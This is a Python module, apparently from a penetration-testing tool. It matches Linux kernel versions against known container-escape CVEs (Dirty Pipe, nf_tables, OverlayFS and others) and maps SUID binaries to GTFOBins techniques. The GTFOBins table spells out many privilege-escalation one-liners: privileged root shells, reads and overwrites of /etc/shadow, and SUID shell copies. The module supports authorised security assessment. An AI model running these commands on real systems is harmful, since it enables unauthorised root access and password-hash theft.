"""Dynamic privesc enrichment — kernel CVE correlation and GTFOBins SUID lookup.

Static datasets ship with the tool for offline pentesting. Optional online
enrichment via OSV.dev API for additional/newer kernel CVEs.
"""

import json
import re
import sys
import urllib.error
import urllib.request


def _parse_kernel_version(version_str):
    """Parse kernel version string into comparable tuple.

    Examples: "5.15.0-1234.el8" -> (5, 15, 0)
              "6.19.14-200.fc43.x86_64" -> (6, 19, 14)
    """
    match = re.match(r"(\d+)\.(\d+)\.(\d+)", version_str.strip())
    if not match:
        return None
    return (int(match.group(1)), int(match.group(2)), int(match.group(3)))


CONTAINER_ESCAPE_CVES = {
    "CVE-2022-0847": {
        "name": "Dirty Pipe",
        "min": (5, 8, 0),
        "fixed": (5, 16, 11),
        "fixed_lts": {"5.15": (5, 15, 25), "5.10": (5, 10, 102)},
        "cvss": 7.8,
        "description": "Pipe buffer flag overwrite allows overwriting arbitrary read-only files including SUID binaries",
        "requires": "none",
    },
    "CVE-2022-0185": {
        "name": "Heap overflow in fsconfig",
        "min": (5, 1, 0),
        "fixed": (5, 16, 2),
        "fixed_lts": {"5.15": (5, 15, 5)},
        "cvss": 7.8,
        "description": "Heap overflow in legacy_parse_param enables container escape with CAP_SYS_ADMIN",
        "requires": "CAP_SYS_ADMIN (or unprivileged user namespaces)",
    },
    "CVE-2024-1086": {
        "name": "nf_tables use-after-free",
        "min": (5, 14, 0),
        "fixed": (6, 8, 0),
        "fixed_lts": {"6.7": (6, 7, 3), "6.6": (6, 6, 15), "6.1": (6, 1, 76), "5.15": (5, 15, 149)},
        "cvss": 7.8,
        "description": "Use-after-free in nf_tables enables container escape via netfilter",
        "requires": "unprivileged user namespaces (or CAP_NET_ADMIN)",
    },
    "CVE-2021-22555": {
        "name": "Netfilter heap OOB write",
        "min": (2, 6, 19),
        "fixed": (5, 12, 0),
        "fixed_lts": {},
        "cvss": 7.8,
        "description": "Heap out-of-bounds write in netfilter IPT_SO_SET_REPLACE enables privilege escalation",
        "requires": "unprivileged user namespaces",
    },
    "CVE-2022-0492": {
        "name": "Cgroups release_agent escape",
        "min": (2, 6, 24),
        "fixed": (5, 17, 0),
        "fixed_lts": {"5.16": (5, 16, 12)},
        "cvss": 7.0,
        "description": "Missing capability check allows cgroup release_agent container escape",
        "requires": "CAP_SYS_ADMIN + cgroup v1",
    },
    "CVE-2021-3493": {
        "name": "OverlayFS privilege escalation",
        "min": (5, 11, 0),
        "fixed": (5, 11, 12),
        "fixed_lts": {},
        "cvss": 7.8,
        "description": "OverlayFS does not properly validate user namespaces, enables local privilege escalation",
        "requires": "unprivileged user namespaces + overlayfs",
    },
    "CVE-2022-2588": {
        "name": "Route4 cls use-after-free",
        "min": (3, 18, 0),
        "fixed": (6, 0, 0),
        "fixed_lts": {"5.19": (5, 19, 2), "5.15": (5, 15, 61)},
        "cvss": 7.8,
        "description": "Use-after-free in route4 classifier enables container escape",
        "requires": "CAP_NET_ADMIN (or unprivileged user namespaces)",
    },
    "CVE-2023-0386": {
        "name": "OverlayFS SUID copy-up",
        "min": (5, 11, 0),
        "fixed": (6, 2, 0),
        "fixed_lts": {"6.1": (6, 1, 14)},
        "cvss": 7.8,
        "description": "OverlayFS does not check SUID permissions during copy-up, enables privilege escalation",
        "requires": "overlayfs mount capability",
    },
    "CVE-2023-32233": {
        "name": "nf_tables batch request UAF",
        "min": (5, 15, 0),
        "fixed": (6, 4, 0),
        "fixed_lts": {"6.3": (6, 3, 5), "6.2": (6, 2, 15), "6.1": (6, 1, 28)},
        "cvss": 7.8,
        "description": "Use-after-free in nf_tables batch requests enables privilege escalation",
        "requires": "CAP_NET_ADMIN (or unprivileged user namespaces)",
    },
    "CVE-2024-21626": {
        "name": "Leaky Vessels (runc)",
        "min": (0, 0, 0),
        "fixed": (99, 99, 99),
        "fixed_lts": {},
        "cvss": 8.6,
        "description": "runc container escape via /proc/self/fd leak during container creation",
        "requires": "container runtime runc < 1.1.12",
    },
    "CVE-2023-2640": {
        "name": "GameOver(lay) Ubuntu OverlayFS",
        "min": (5, 15, 0),
        "fixed": (6, 5, 0),
        "fixed_lts": {},
        "cvss": 7.8,
        "description": "Ubuntu-specific OverlayFS privilege escalation via setattr bypass",
        "requires": "Ubuntu kernel + unprivileged user namespaces",
    },
    "CVE-2020-14386": {
        "name": "AF_PACKET buffer overflow",
        "min": (4, 6, 0),
        "fixed": (5, 9, 0),
        "fixed_lts": {"5.8": (5, 8, 10), "5.4": (5, 4, 65)},
        "cvss": 7.8,
        "description": "Memory corruption in AF_PACKET enables privilege escalation from container",
        "requires": "CAP_NET_RAW",
    },
    "CVE-2021-31440": {
        "name": "eBPF verifier bypass",
        "min": (5, 7, 0),
        "fixed": (5, 12, 3),
        "fixed_lts": {"5.11": (5, 11, 20), "5.10": (5, 10, 36)},
        "cvss": 7.0,
        "description": "eBPF verifier bounds tracking error enables privilege escalation",
        "requires": "CAP_SYS_ADMIN or unprivileged BPF",
    },
}

GTFOBINS_SUID = {
    "aa-exec": {"technique": "aa-exec -p unconfined -- /bin/sh -p", "category": "shell"},
    "ab": {"technique": "ab -c1 -n1 http://localhost/ -T content -p /etc/shadow", "category": "file_read"},
    "ar": {"technique": "ar r /dev/null /etc/shadow; ar t /dev/null", "category": "file_read"},
    "aria2c": {"technique": "aria2c -o- file:///etc/shadow", "category": "file_read"},
    "arp": {"technique": "arp -v -f /etc/shadow", "category": "file_read"},
    "ash": {"technique": "/bin/ash -p", "category": "shell"},
    "atobm": {"technique": "atobm /etc/shadow 2>&1", "category": "file_read"},
    "awk": {"technique": "awk 'BEGIN {system(\"/bin/sh -p\")}'", "category": "shell"},
    "base32": {"technique": "base32 /etc/shadow | base32 -d", "category": "file_read"},
    "base64": {"technique": "base64 /etc/shadow | base64 -d", "category": "file_read"},
    "basenc": {"technique": "basenc --base64 /etc/shadow | basenc -d --base64", "category": "file_read"},
    "bash": {"technique": "bash -p", "category": "shell"},
    "bridge": {"technique": "bridge -b /etc/shadow", "category": "file_read"},
    "busybox": {"technique": "busybox sh -p", "category": "shell"},
    "cat": {"technique": "cat /etc/shadow", "category": "file_read"},
    "chmod": {"technique": "chmod 6777 /bin/sh", "category": "suid_propagation"},
    "chown": {"technique": "chown $(id -u):$(id -g) /etc/shadow", "category": "file_write"},
    "chroot": {"technique": "chroot / /bin/sh -p", "category": "shell"},
    "column": {"technique": "column /etc/shadow", "category": "file_read"},
    "comm": {"technique": "comm /etc/shadow /dev/null", "category": "file_read"},
    "cp": {"technique": "cp /bin/sh /tmp/sh; chmod +s /tmp/sh", "category": "suid_propagation"},
    "csh": {"technique": "csh -b", "category": "shell"},
    "curl": {"technique": "curl file:///etc/shadow", "category": "file_read"},
    "cut": {"technique": "cut -d '' -f1 /etc/shadow", "category": "file_read"},
    "dash": {"technique": "dash -p", "category": "shell"},
    "dialog": {"technique": "dialog --textbox /etc/shadow 0 0", "category": "file_read"},
    "diff": {"technique": "diff --line-format=%L /dev/null /etc/shadow", "category": "file_read"},
    "dig": {"technique": "dig -f /etc/shadow", "category": "file_read"},
    "docker": {"technique": "docker run -v /:/mnt --rm -it alpine chroot /mnt sh", "category": "shell"},
    "ed": {"technique": "ed /etc/shadow", "category": "file_read"},
    "emacs": {"technique": "emacs -Q -nw --eval '(term \"/bin/sh -p\")'", "category": "shell"},
    "env": {"technique": "env /bin/sh -p", "category": "shell"},
    "expand": {"technique": "expand /etc/shadow", "category": "file_read"},
    "expect": {"technique": "expect -c 'spawn /bin/sh -p;interact'", "category": "shell"},
    "file": {"technique": "file -f /etc/shadow", "category": "file_read"},
    "find": {"technique": "find . -exec /bin/sh -p \\;", "category": "shell"},
    "flock": {"technique": "flock -u / /bin/sh -p", "category": "shell"},
    "fmt": {"technique": "fmt /etc/shadow", "category": "file_read"},
    "fold": {"technique": "fold /etc/shadow", "category": "file_read"},
    "gawk": {"technique": "gawk 'BEGIN {system(\"/bin/sh -p\")}'", "category": "shell"},
    "gdb": {"technique": "gdb -nx -ex 'python import os; os.execl(\"/bin/sh\",\"sh\",\"-p\")' -ex quit", "category": "shell"},
    "gimp": {"technique": "gimp -idf --batch-interpreter=python-fu-eval -b 'import os; os.system(\"/bin/sh -p\")'", "category": "shell"},
    "grep": {"technique": "grep '' /etc/shadow", "category": "file_read"},
    "head": {"technique": "head -c 1G /etc/shadow", "category": "file_read"},
    "hexdump": {"technique": "hexdump -C /etc/shadow", "category": "file_read"},
    "highlight": {"technique": "highlight --no-doc --failsafe /etc/shadow", "category": "file_read"},
    "hping3": {"technique": "hping3 --file /etc/shadow --sign xxx --count 1", "category": "file_read"},
    "install": {"technique": "install -m 6777 /bin/sh /tmp/sh", "category": "suid_propagation"},
    "ionice": {"technique": "ionice /bin/sh -p", "category": "shell"},
    "ip": {"technique": "ip netns add foo; ip netns exec foo /bin/sh -p", "category": "shell"},
    "jq": {"technique": "jq -Rn 'input' /etc/shadow", "category": "file_read"},
    "ksh": {"technique": "ksh -p", "category": "shell"},
    "ksshell": {"technique": "ksshell -i /etc/shadow", "category": "file_read"},
    "less": {"technique": "less /etc/shadow → !sh -p", "category": "shell"},
    "ln": {"technique": "ln -fs /etc/shadow /tmp/link", "category": "file_read"},
    "logsave": {"technique": "logsave /dev/null /bin/sh -p", "category": "shell"},
    "look": {"technique": "look '' /etc/shadow", "category": "file_read"},
    "lua": {"technique": "lua -e 'os.execute(\"/bin/sh -p\")'", "category": "shell"},
    "make": {"technique": "make -s --eval=$'x:\\n\\t-/bin/sh -p'", "category": "shell"},
    "mawk": {"technique": "mawk 'BEGIN {system(\"/bin/sh -p\")}'", "category": "shell"},
    "more": {"technique": "more /etc/shadow → !sh -p", "category": "shell"},
    "mount": {"technique": "mount -o bind /bin/sh /usr/bin/mount", "category": "shell"},
    "mv": {"technique": "mv /bin/sh /tmp/mv_sh", "category": "file_write"},
    "nano": {"technique": "nano /etc/shadow → ^R^X → reset; sh -p", "category": "shell"},
    "nawk": {"technique": "nawk 'BEGIN {system(\"/bin/sh -p\")}'", "category": "shell"},
    "nice": {"technique": "nice /bin/sh -p", "category": "shell"},
    "nl": {"technique": "nl /etc/shadow", "category": "file_read"},
    "nmap": {"technique": "nmap --interactive → !sh (old); echo 'os.execute(\"/bin/sh -p\")' > /tmp/x.nse && nmap --script=/tmp/x.nse", "category": "shell"},
    "node": {"technique": "node -e 'require(\"child_process\").spawn(\"/bin/sh\",[\"-p\"],{stdio:[0,1,2]})'", "category": "shell"},
    "nohup": {"technique": "nohup /bin/sh -p -c 'sh -p <$(tty) >$(tty) 2>$(tty)'", "category": "shell"},
    "od": {"technique": "od -An -c -w9999 /etc/shadow", "category": "file_read"},
    "openssl": {"technique": "openssl enc -in /etc/shadow", "category": "file_read"},
    "paste": {"technique": "paste /etc/shadow", "category": "file_read"},
    "perl": {"technique": "perl -e 'exec \"/bin/sh -p\"'", "category": "shell"},
    "pg": {"technique": "pg /etc/shadow → !sh -p", "category": "shell"},
    "php": {"technique": "php -r 'pcntl_exec(\"/bin/sh\",[\"-p\"]);'", "category": "shell"},
    "pic": {"technique": "pic -U /etc/shadow", "category": "file_read"},
    "pr": {"technique": "pr /etc/shadow", "category": "file_read"},
    "python": {"technique": "python -c 'import os; os.execl(\"/bin/sh\",\"sh\",\"-p\")'", "category": "shell"},
    "python3": {"technique": "python3 -c 'import os; os.execl(\"/bin/sh\",\"sh\",\"-p\")'", "category": "shell"},
    "readelf": {"technique": "readelf -a @/etc/shadow", "category": "file_read"},
    "restic": {"technique": "restic backup -r /tmp/backup -p /etc/shadow /", "category": "file_read"},
    "rev": {"technique": "rev /etc/shadow | rev", "category": "file_read"},
    "rlwrap": {"technique": "rlwrap /bin/sh -p", "category": "shell"},
    "rsync": {"technique": "rsync -e 'sh -p -c \"sh -p 0<&2 1>&2\"' 127.0.0.1:/dev/null", "category": "shell"},
    "ruby": {"technique": "ruby -e 'exec \"/bin/sh -p\"'", "category": "shell"},
    "run-parts": {"technique": "run-parts --new-session --regex '^sh$' /bin --arg '-p'", "category": "shell"},
    "sed": {"technique": "sed -n '1p' /etc/shadow", "category": "file_read"},
    "setarch": {"technique": "setarch $(arch) /bin/sh -p", "category": "shell"},
    "sh": {"technique": "sh -p", "category": "shell"},
    "shuf": {"technique": "shuf /etc/shadow", "category": "file_read"},
    "socat": {"technique": "socat stdin exec:/bin/sh,pty,stderr,setsid,sigint,sane", "category": "shell"},
    "sort": {"technique": "sort /etc/shadow", "category": "file_read"},
    "split": {"technique": "split /etc/shadow /tmp/out", "category": "file_read"},
    "ss": {"technique": "ss -a -F /etc/shadow", "category": "file_read"},
    "start-stop-daemon": {"technique": "start-stop-daemon -n doesnt_exist -S -x /bin/sh -- -p", "category": "shell"},
    "stdbuf": {"technique": "stdbuf -oL /bin/sh -p", "category": "shell"},
    "strace": {"technique": "strace -o /dev/null /bin/sh -p", "category": "shell"},
    "strings": {"technique": "strings /etc/shadow", "category": "file_read"},
    "su": {"technique": "su (default SUID, not exploitable without password)", "category": "info"},
    "tail": {"technique": "tail /etc/shadow", "category": "file_read"},
    "tar": {"technique": "tar xf /etc/shadow -I '/bin/sh -p -c \"sh -p 1>&2\"'", "category": "shell"},
    "taskset": {"technique": "taskset 1 /bin/sh -p", "category": "shell"},
    "tee": {"technique": "echo data | tee /etc/shadow", "category": "file_write"},
    "tclsh": {"technique": "tclsh → exec /bin/sh -p <@stdin >@stdout 2>@stderr", "category": "shell"},
    "time": {"technique": "time /bin/sh -p", "category": "shell"},
    "timeout": {"technique": "timeout 7d /bin/sh -p", "category": "shell"},
    "troff": {"technique": "troff /etc/shadow", "category": "file_read"},
    "ul": {"technique": "ul /etc/shadow", "category": "file_read"},
    "unexpand": {"technique": "unexpand /etc/shadow", "category": "file_read"},
    "uniq": {"technique": "uniq /etc/shadow", "category": "file_read"},
    "unshare": {"technique": "unshare /bin/sh -p", "category": "shell"},
    "vim": {"technique": "vim -c ':!/bin/sh -p'", "category": "shell"},
    "watch": {"technique": "watch -x /bin/sh -p -c 'reset; exec sh -p 1>&0 2>&0'", "category": "shell"},
    "wc": {"technique": "wc --files0-from /etc/shadow", "category": "file_read"},
    "wget": {"technique": "wget -i /etc/shadow", "category": "file_read"},
    "xargs": {"technique": "xargs -a /dev/null -I{} /bin/sh -p", "category": "shell"},
    "xxd": {"technique": "xxd /etc/shadow | xxd -r", "category": "file_read"},
    "zip": {"technique": "zip /tmp/x.zip /etc/shadow -T -TT 'sh -p #'", "category": "shell"},
    "zsh": {"technique": "zsh", "category": "shell"},
}


def match_kernel_cves(kernel_version_str):
    """Match a kernel version against known container escape CVEs.

    Returns list of matching CVE dicts with id, name, cvss, description, requires.
    """
    version = _parse_kernel_version(kernel_version_str)
    if not version:
        return []

    matches = []
    for cve_id, cve in CONTAINER_ESCAPE_CVES.items():
        if cve_id == "CVE-2024-21626":
            continue

        if version < cve["min"]:
            continue

        is_fixed = False
        for lts_branch, lts_fixed in cve.get("fixed_lts", {}).items():
            branch_parts = tuple(int(x) for x in lts_branch.split("."))
            if version[:2] == branch_parts[:2] and version >= lts_fixed:
                is_fixed = True
                break

        if not is_fixed and version >= cve["fixed"]:
            is_fixed = True

        if not is_fixed:
            matches.append({
                "id": cve_id,
                "name": cve["name"],
                "cvss": cve["cvss"],
                "description": cve["description"],
                "requires": cve["requires"],
            })

    return matches


def match_gtfobins(binary_name):
    """Look up a binary name in the GTFOBins SUID database.

    Returns dict with technique and category, or None.
    """
    name = binary_name.split("/")[-1] if "/" in binary_name else binary_name
    return GTFOBINS_SUID.get(name)


def enrich_from_osv(kernel_version_str, timeout=5):
    """Query OSV.dev API for kernel CVEs. Returns list of CVE dicts or [] on failure."""
    try:
        url = "https://api.osv.dev/v1/query"
        payload = json.dumps({
            "package": {"name": "linux", "ecosystem": "Linux"},
            "version": kernel_version_str.strip(),
        }).encode()
        req = urllib.request.Request(url, data=payload, headers={"Content-Type": "application/json"})
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            data = json.loads(resp.read())
            results = []
            for vuln in data.get("vulns", []):
                vuln_id = vuln.get("id", "")
                if not vuln_id.startswith("CVE-"):
                    continue
                if vuln_id in CONTAINER_ESCAPE_CVES:
                    continue
                severity = vuln.get("database_specific", {}).get("severity", "")
                results.append({
                    "id": vuln_id,
                    "name": vuln.get("summary", vuln_id)[:80],
                    "cvss": 0.0,
                    "description": vuln.get("details", "")[:200],
                    "requires": "unknown",
                    "source": "osv.dev",
                })
            return results
    except Exception as e:
        print(f"   ⚠️  OSV.dev enrichment failed: {e}", file=sys.stderr)
        return []
